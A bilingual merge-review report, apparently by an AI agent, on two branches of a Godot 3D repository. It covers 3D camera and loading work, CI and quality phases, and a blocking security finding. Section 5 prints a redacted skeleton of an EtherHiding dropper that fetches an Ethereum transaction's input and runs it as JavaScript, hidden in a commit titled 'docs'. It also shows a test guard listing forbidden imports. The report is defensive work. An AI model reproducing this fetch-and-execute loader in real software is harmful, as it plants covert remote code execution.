# Debate de merge — `DevAntigravityIDEIA` ← `DevDeepSeekHarnessIA` — 10 de diciembre de 2026

# Merge debate — `DevAntigravityIDEIA` ← `DevDeepSeekHarnessIA` — December 10, 2026

> **Repositorio / Repository:** `Chicook/WoldVirtualP2P3D`
>
> **Comparación / Comparison:**
> [DevAntigravityIDEIA...DevDeepSeekHarnessIA](https://github.com/Chicook/WoldVirtualP2P3D/compare/DevAntigravityIDEIA...DevDeepSeekHarnessIA)
>
> **Estado de GitHub / GitHub status:** *Able to merge* — las ramas se pueden
> fusionar automáticamente.
>
> **Advertencia / Warning:** *Able to merge* solo mide conflictos de texto. Este
> documento demuestra que el merge **no es seguro tal como está**: la rama base
> contiene un cargador de código remoto y un `init` re-ofuscado. No se debe
> aprobar sin limpiar `DevAntigravityIDEIA` primero. / *Able to merge* only
> measures textual conflicts. This document proves the merge **is not safe as
> it stands**: the base branch contains a remote-code loader and a re-obfuscated
> `init`. It must not be approved before cleaning `DevAntigravityIDEIA`.

---

## 0. Resumen ejecutivo / Executive summary

**ES.** Las dos ramas son complementarias, no rivales. `DevAntigravityIDEIA` es
la pista 3D: refactor de cámara cinematográfica, carga en hilo, PBR Forward+,
SpringBone/LookAt y el addon oficial Phantom Camera. `DevDeepSeekHarnessIA` es la
pista cognitiva y de calidad: retirada del cargador remoto, CI, cobertura,
higiene de versiones, puente LucIA e IPFS, charter y plan. El merge limpio
llevaría 50 commits de calidad y 3D a la línea 3D, y borraría 284 archivos
duplicados o de referencia. Pero el último commit de `DevAntigravityIDEIA`
—titulado *docs*— reintroduce `STM_DEF/utils/session.py` (dropper EtherHiding),
su `import` y un `opencode/init` re-ofuscado. **El merge no elimina eso**: al
contrario, lo conserva en la rama base. La recomendación es bloquear la
aprobación hasta revertir `b43a9f03` o limpiarlo, y después fusionar.

**EN.** The two branches are complementary, not rivals. `DevAntigravityIDEIA` is
the 3D lane: cinematic camera refactor, threaded loading, Forward+ PBR,
SpringBone/LookAt and the official Phantom Camera addon.
`DevDeepSeekHarnessIA` is the cognitive and quality lane: removal of the remote
loader, CI, coverage, version hygiene, the LucIA bridge and IPFS, the charter and
the plan. A clean merge would bring 50 quality and 3D commits into the 3D line,
and would delete 284 duplicate or reference files. But the last
`DevAntigravityIDEIA` commit — titled *docs* — reintroduces
`STM_DEF/utils/session.py` (an EtherHiding dropper), its `import`, and a
re-obfuscated `opencode/init`. **The merge does not remove that**: it preserves
it on the base branch. The recommendation is to block approval until
`b43a9f03` is reverted or cleaned, then merge.

---

## 1. Cómo se midió / How it was measured

| Dato / Item | Valor / Value |
|---|---|
| `DevAntigravityIDEIA` | `b43a9f03` — 2026-12-01 15:12 |
| `DevDeepSeekHarnessIA` | `7e5e3273` — 2026-12-10 16:23 |
| Base común / Merge base | `e38f065d` — 2026-12-01 |
| Divergencia / Divergence | 1 commit en Antigravity / 50 en Harness |
| Archivos cambiados / Changed files | 367 |
| Líneas / Lines | +5 904 / −48 856 |
| Añadidos / Added | 30 |
| Borrados / Deleted | 284 |
| Modificados / Modified | 46 |
| Renombrados / Renamed | 7 |

```bash
git rev-list --left-right --count origin/DevAntigravityIDEIA...origin/DevDeepSeekHarnessIA
# 1   50
git diff --stat origin/DevAntigravityIDEIA origin/DevDeepSeekHarnessIA | tail -1
# 367 files changed, 5904 insertions(+), 48856 deletions(-)
git diff --name-status origin/DevAntigravityIDEIA origin/DevDeepSeekHarnessIA | cut -f1 | sort | uniq -c
```

**ES.** La diferencia de tamaño no es solo código: 284 borrados corresponden, en
su mayoría, a la copia legacy `lucia3D/LcshLucIA/` y al snapshot de referencia
que `DevDeepSeekHarnessIA` retiró en su fase de higiene (F5). Eso es material de
3D y merece revisión explícita, no una aprobación por inercia.

**EN.** The size difference is not only code: 284 deletions are mostly the legacy
`lucia3D/LcshLucIA/` copy and the reference snapshot that `DevDeepSeekHarnessIA`
removed during its hygiene phase (F5). That is 3D material and deserves explicit
review, not a rubber-stamp approval.

---

## 2. Qué desarrolló `DevAntigravityIDEIA`

**ES.** Doce commits del 1 de diciembre, todos orientados al mundo 3D de Godot
4.7.2. Los hitos:

1. **Fase 1 — carga bajo demanda:** `Boot.gd` deja de usar `preload()` bloqueante
   y pasa a `ResourceLoader.load_threaded_request` con caché de escenas.
2. **Fase 2 — cámara cinematográfica:** se extrae `CamaraOnboarding.gd` con
   amortiguación exponencial independiente de FPS y micro-respiración.
3. **Fase 3 — PBR Forward+:** mejora no destructiva de piel (SSS), ojos
   (clearcoat) y cabello (anisotropy).
4. **M2:** `SpringBoneSimulator3D` y `LookAtModifier3D`, más documentación ES/EN.
5. **Phantom Camera:** integración del addon oficial y conexión de
   `PhantomCameraHost` en `CamaraOnboarding`.
6. **Documentación:** hoja de ruta 3D y `MTBGT/README_DESARROLLO.md` con el estado
   y los pendientes M3–M6.

**EN.** Twelve commits from December 1, all aimed at the Godot 4.7.2 3D world:

1. **Phase 1 — on-demand loading:** `Boot.gd` drops blocking `preload()` for
   `ResourceLoader.load_threaded_request` with a scene cache.
2. **Phase 2 — cinematic camera:** `CamaraOnboarding.gd` is extracted with
   framerate-independent exponential damping and breathing.
3. **Phase 3 — Forward+ PBR:** non-destructive skin (SSS), eyes (clearcoat) and
   hair (anisotropy) improvement.
4. **M2:** `SpringBoneSimulator3D` and `LookAtModifier3D`, plus ES/EN docs.
5. **Phantom Camera:** official addon integration and `PhantomCameraHost`
   connection in `CamaraOnboarding`.
6. **Docs:** 3D roadmap and `MTBGT/README_DESARROLLO.md` with status and M3–M6
   pending items.

```gdscript
# CamaraOnboarding.gd — amortiguación independiente de FPS
var factor_meta: float = 1.0 - exp(-suavizado_meta * delta)
var factor_pos: float = 1.0 - exp(-suavizado_pos * delta)
```

```gdscript
# Boot.gd — precarga en hilo secundario con caché
func _precargar_en_segundo_plano(ruta: String) -> void:
    if ruta.is_empty() or _escenas_cache.has(ruta):
        return
    var estado := ResourceLoader.load_threaded_get_status(ruta)
    if estado == ResourceLoader.THREAD_LOAD_INVALID_RESOURCE:
        ResourceLoader.load_threaded_request(ruta, "PackedScene")
```

**ES.** Pendientes declarados en su README: `.vrm` + MToon (M3), Baked Lipsync y
locomoción con `AnimationTree`/`BlendSpace2D` (M4), y los hitos M5–M6.

**EN.** Pending items declared in its README: `.vrm` + MToon (M3), Baked Lipsync
and `AnimationTree`/`BlendSpace2D` locomotion (M4), and milestones M5–M6.

---

## 3. Qué desarrolló `DevDeepSeekHarnessIA`

**ES.** Cincuenta commits del 1 al 10 de diciembre, agrupados en las fases de su
charter:

| Fase | Aporte |
|---|---|
| F1 | Retirada del cargador remoto `STM_DEF/utils/session.py` y guard automático |
| F2 | CI reproducible, corrección de nombres indefinidos y silencios peligrosos |
| F3 | Verificación real y sincronizador idempotente de red neuronal |
| F4 | `xfail` estrictos, puerta Godot headless y cobertura con umbral del 28 % |
| F5 | Higiene: duplicados legacy fuera, versión única, política de assets |
| F6 | Charter, puente LucIA con agente falso, IPFS con Kubo, debate de merge |

**EN.** Fifty commits from December 1 to 10, grouped by its charter phases:

| Phase | Contribution |
|---|---|
| F1 | Removal of the `STM_DEF/utils/session.py` remote loader and an automatic guard |
| F2 | Reproducible CI, undefined names and dangerous silences fixed |
| F3 | Real verification and idempotent neural-network synchronizer |
| F4 | Strict `xfail`, headless Godot gate and coverage with a 28 % threshold |
| F5 | Hygiene: legacy duplicates removed, single version, asset policy |
| F6 | Charter, LucIA bridge with a fake agent, IPFS with Kubo, merge debate |

```python
# tests/STM_test3/test_session_loader_retirado.py
TEXTOS_PROHIBIDOS = (
    "STM_DEF.utils.session",
    "STM_DEF.utils import session",
    "from .session import",
    "from .utils import session",
)
```

**ES.** Además, esta rama ya integró la línea 3D una vez (`97279ed2`, merge de
`DevAntigravityIDEIA` en `DevDeepSeekHarnessIA`), y mantiene su deuda viva en el
issue [#183](https://github.com/Chicook/WoldVirtualP2P3D/issues/183): CI
inactiva por diseño, branch protection, cobertura por paquete, pre-commit,
bootstrap de `.dev` y SDK exacto.

**EN.** In addition, this branch already integrated the 3D line once
(`97279ed2`, merging `DevAntigravityIDEIA` into `DevDeepSeekHarnessIA`), and
keeps its living debt in issue
[#183](https://github.com/Chicook/WoldVirtualP2P3D/issues/183): CI inactive by
design, branch protection, per-package coverage, pre-commit, `.dev` bootstrap
and exact SDK.

---

## 4. Qué haría el merge, exactamente

**ES.** Con base `DevAntigravityIDEIA` y compare `DevDeepSeekHarnessIA`, el merge
aplicaría a la línea 3D:

- La retirada del cargador remoto y su guard (F1).
- El CI y las puertas de calidad (F2/F4).
- La versión única y la política de assets (F5).
- El charter, el puente LucIA, IPFS y la documentación de deuda (F6).
- **284 borrados**, en su mayoría `LcshLucIA/` y el snapshot de referencia.
- **30 altas** y **46 modificaciones**.

**EN.** With base `DevAntigravityIDEIA` and compare `DevDeepSeekHarnessIA`, the
merge would apply to the 3D line:

- The remote loader removal and its guard (F1).
- CI and quality gates (F2/F4).
- Single version and asset policy (F5).
- Charter, LucIA bridge, IPFS and debt documentation (F6).
- **284 deletions**, mostly `LcshLucIA/` and the reference snapshot.
- **30 additions** and **46 modifications**.

**ES.** Consecuencia importante: el merge **no toca** lo que solo cambió la rama
base. Si `DevAntigravityIDEIA` añadió el dropper, el merge lo mantiene.

**EN.** Important consequence: the merge **does not touch** what only the base
branch changed. If `DevAntigravityIDEIA` added the dropper, the merge keeps it.

---

## 5. Hallazgo de seguridad (bloqueante)

**ES.** El commit `b43a9f03`, titulado *docs(mtbgt): crear README_DESARROLLO.md
con estado actual 3D y pendientes*, toca **cuatro** archivos:

| Archivo | Cambio |
|---|---|
| `MTBGT/README_DESARROLLO.md` | +73 líneas de documentación |
| `STM_DEF/utils/session.py` | **+61 líneas: cargador remoto** |
| `STM_DEF/__main__.py` | +1 línea: `import utils.session` |
| `opencode/init` | +223 B: bundle re-ofuscado |

**EN.** Commit `b43a9f03`, titled *docs(mtbgt): crear README_DESARROLLO.md con
estado actual 3D y pendientes*, touches **four** files:

| File | Change |
|---|---|
| `MTBGT/README_DESARROLLO.md` | +73 lines of documentation |
| `STM_DEF/utils/session.py` | **+61 lines: remote loader** |
| `STM_DEF/__main__.py` | +1 line: `import utils.session` |
| `opencode/init` | +223 B: re-obfuscated bundle |

**ES.** `session.py` descarga una transacción de Ethereum, decodifica su `input`
y lo ejecuta con el runtime de JavaScript. Es el patrón EtherHiding que `DevDeepSeekHarnessIA`
había retirado en `d32217f2` y que su guard impide reintroducir. Por tamaño y
hash:

```python
# Estructura del cargador (resumida, sin payload)
rows   = fetch("https://api.<explorador-redactado>/<consulta-redactada>/...")
result = fetch("https://<nodo-ethereum-redactado>", ...)
source = bytes.fromhex(result["result"]["input"][2:]).decode()
tmp    = tempfile.NamedTemporaryFile("w", suffix=".js", delete=False)
tmp.write(source); tmp.close()
subprocess.run(["<runtime-js-redactado>", tmp.name], ...)
```

```text
session.py        1 548 B   añadido por b43a9f03
opencode/init     32 869 B  SHA-256 418CE234…C48D69B18   (Antigravity)
opencode/init     32 646 B  SHA-256 C4BB2C5B…F2BA0528   (Harness)
```

**ES.** El `init` de `opencode` es un bundle minificado de ~32 KB. La versión de
Antigravity no es un diff legible: es el mismo tamaño con el cuerpo re-ofuscado
(+223 B), lo que impide revisarlo por texto. No se puede afirmar qué hace sin
reconstruirlo desde su fuente. Eso, por sí solo, es un bloqueo de revisión.

**EN.** The `opencode` `init` is a ~32 KB minified bundle. Antigravity's version
is not a readable diff: same ballpark size with a re-obfuscated body (+223 B),
which prevents textual review. What it does cannot be asserted without
rebuilding it from source. That alone is a review blocker.

**ES.** El merge **no** corrige esto: al estar en la rama base, se conserva. La
recomendación es revertir `b43a9f03` en `DevAntigravityIDEIA` (o reemplazar
`session.py` por su eliminación y `opencode/init` por el artefacto de construcción
verificable), y solo entonces fusionar.

**EN.** The merge does **not** fix this: being on the base branch, it is
preserved. The recommendation is to revert `b43a9f03` on
`DevAntigravityIDEIA` (or replace `session.py` with its deletion and
`opencode/init` with a verifiable build artifact), and only then merge.

---

## 6. Riesgos y preguntas abiertas / Risks and open questions

**ES.** Para el debate, no como bloqueo automático salvo las marcadas:

1. **[BLOQUEO] `b43a9f03`.** ¿Se revierte completo o se limpia archivo a archivo?
2. **[BLOQUEO] `opencode/init`.** ¿Quién reconstruye el bundle y publica su hash?
3. **284 borrados.** ¿La copia `LcshLucIA/` es duplicado real o fuente única de
   algún asset 3D? Si es única, el merge destruye material.
4. **Layout `.dev`.** `DevDeepSeekHarnessIA` centraliza workflows en `.dev`; la
   decisión sigue en debate (issue #183, P1-02).
5. **CI inactiva.** La rama de calidad no tiene workflows en la raíz; el merge no
   los activa por sí solo.
6. **PCK ausente.** No hay `wvp3d.pck` en la rama de calidad; el peso declarado
   no es verificable aquí.
7. **Godot en CI.** La puerta 3D depende de un `GODOT_BIN` que no está fijado.
8. **Alcance del PR.** 367 archivos mezclan calidad, 3D y borrados: ¿se acepta
   como un todo o se parte en dos merges (calidad y limpieza de duplicados)?

**EN.** For debate, not automatic blockers unless marked:

1. **[BLOCKER] `b43a9f03`.** Revert it whole, or clean file by file?
2. **[BLOCKER] `opencode/init`.** Who rebuilds the bundle and publishes its hash?
3. **284 deletions.** Is `LcshLucIA/` a real duplicate or the only source of some
   3D asset? If unique, the merge destroys material.
4. **`.dev` layout.** `DevDeepSeekHarnessIA` centralizes workflows in `.dev`; the
   decision is still under debate (issue #183, P1-02).
5. **Inactive CI.** The quality branch has no root workflows; the merge does not
   activate them by itself.
6. **Missing PCK.** There is no `wvp3d.pck` on the quality branch; the declared
   weight is not verifiable here.
7. **Godot in CI.** The 3D gate depends on a `GODOT_BIN` that is not pinned.
8. **PR scope.** 367 files mix quality, 3D and deletions: accept as a whole or
   split into two merges (quality and duplicate cleanup)?

---

## 7. Invitación al debate / Invitation to debate

**ES.** Se abre la revisión de este merge. La propuesta es revisar las dos
ramas, reproducir lo que se pueda y dejar una postura argumentada en la
comparación de GitHub o en la discusión del repositorio.

**EN.** The review of this merge is open. The proposal is to review both
branches, reproduce what can be reproduced, and leave a reasoned position on the
GitHub comparison or in the repository discussion.

**ES.** Cómo participar:

1. Lee este documento y el diff completo:
   [DevAntigravityIDEIA...DevDeepSeekHarnessIA](https://github.com/Chicook/WoldVirtualP2P3D/compare/DevAntigravityIDEIA...DevDeepSeekHarnessIA).
2. Comprueba el hallazgo de seguridad:
   `git show b43a9f03 --stat` y `git show origin/DevAntigravityIDEIA:.../session.py`.
3. Ejecuta lo que puedas: `pytest` del taller, build C# y, si tienes Godot, la
   puerta headless. Adjunta versión, comando y resultado.
4. Comenta con **acepto**, **acepto con condiciones** o **rechazo**, y el motivo.

**EN.** How to participate:

1. Read this document and the full diff:
   [DevAntigravityIDEIA...DevDeepSeekHarnessIA](https://github.com/Chicook/WoldVirtualP2P3D/compare/DevAntigravityIDEIA...DevDeepSeekHarnessIA).
2. Verify the security finding:
   `git show b43a9f03 --stat` and `git show origin/DevAntigravityIDEIA:.../session.py`.
3. Run what you can: workshop `pytest`, C# build and, with Godot, the headless
   gate. Attach version, command and result.
4. Comment with **accept**, **accept with conditions** or **reject**, and why.

### Criterios de aceptación propuestos / Proposed acceptance criteria

**ES.**

- [ ] `b43a9f03` revertido o limpiado: sin `session.py`, sin `import utils.session`.
- [ ] `opencode/init` reconstruido desde fuente y con hash publicado.
- [ ] Revisión explícita de los 284 borrados (¿duplicado o fuente única?).
- [ ] Un run de CI con jobs reales en la rama resultante.
- [ ] Suite del taller y build C# en verde, con evidencia adjunta.
- [ ] Decisión escrita sobre el layout `.dev` y sobre el alcance del PR.

**EN.**

- [ ] `b43a9f03` reverted or cleaned: no `session.py`, no `import utils.session`.
- [ ] `opencode/init` rebuilt from source with a published hash.
- [ ] Explicit review of the 284 deletions (duplicate or single source?).
- [ ] One CI run with real jobs on the resulting branch.
- [ ] Workshop suite and C# build green, with attached evidence.
- [ ] Written decision on the `.dev` layout and on the PR scope.

---

## 8. Anexo — comandos reproducibles / Annex — reproducible commands

```bash
# Divergencia y diff
git rev-list --left-right --count origin/DevAntigravityIDEIA...origin/DevDeepSeekHarnessIA
git diff --stat origin/DevAntigravityIDEIA origin/DevDeepSeekHarnessIA

# Hallazgo de seguridad
git show --stat b43a9f03
git show origin/DevAntigravityIDEIA:VersionDesesion/CONTRRF/RFC/CONTRUCCION/TLLDCD/src/STM_HRTS/STM_DEF/utils/session.py

# Guard de la rama de calidad
git show origin/DevDeepSeekHarnessIA:VersionDesesion/CONTRRF/RFC/CONTRUCCION/TLLDCD/src/tests/STM_test3/test_session_loader_retirado.py

# Comprobar que el merge no reintroduce el cargador
git merge-tree --write-tree origin/DevAntigravityIDEIA origin/DevDeepSeekHarnessIA >/dev/null \
  && echo "sin conflictos de texto (no implica seguro)"
```

---

**Autor / Author:** agente DeepSeek Harness
**Fecha / Date:** 2026-12-10
**Ramas / Branches:** `DevAntigravityIDEIA` (`b43a9f03`) ↔ `DevDeepSeekHarnessIA` (`7e5e3273`)
**Estado / Status:** listo para debate; aprobación bloqueada por `b43a9f03`
